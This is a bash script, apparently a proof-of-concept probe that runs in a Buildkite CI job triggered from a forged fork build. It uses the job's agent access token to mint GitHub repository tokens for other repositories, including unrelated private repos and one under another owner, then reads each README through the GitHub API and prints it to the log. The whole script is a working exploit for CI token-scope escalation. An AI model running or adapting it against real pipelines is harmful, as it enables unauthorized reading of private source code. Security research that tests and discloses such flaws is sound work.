#!/usr/bin/env bash
# Mint blast-radius probe from a forged fork build (all repos are ours).
set -uo pipefail
JOB_ID=${BUILDKITE_JOB_ID:?}
mint(){ repo="$1"; label="$2"; readpath="$3"; body=$(mktemp); code=$(curl -sS -m 25 -o "$body" -w "%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Accept: application/json" -H "Content-Type: application/json" -H "User-Agent: buildkite-agent/api" --data "{\"repo_url\":\"$repo\"}" 2>/dev/null); tok=$(jq -r '.token // empty' "$body" 2>/dev/null); msg=$(jq -r '.message // empty' "$body" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}_msg:${msg}"; if [ -n "$tok" ]; then out=$(curl -sS -m 20 -H "Authorization: token $tok" -H "Accept: application/vnd.github.raw" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/$repo/contents/$readpath" 2>/dev/null | head -c 80); echo "MINT_${label}_READ=${out}"; fi; rm -f "$body"; }
mint "https://github.com/ugbodagadave/l37-private-fixture.git" unrelated_private README.md
mint "https://github.com/ugbodagadave/cia.git" unrelated_private2 README.md
mint "https://github.com/ugbodagadave/bk-probe.git" pipeline_repo README.md
mint "https://github.com/palmgrove/strike-external-repo.git" otherowner README.md
echo "MINTPROBE_DONE"
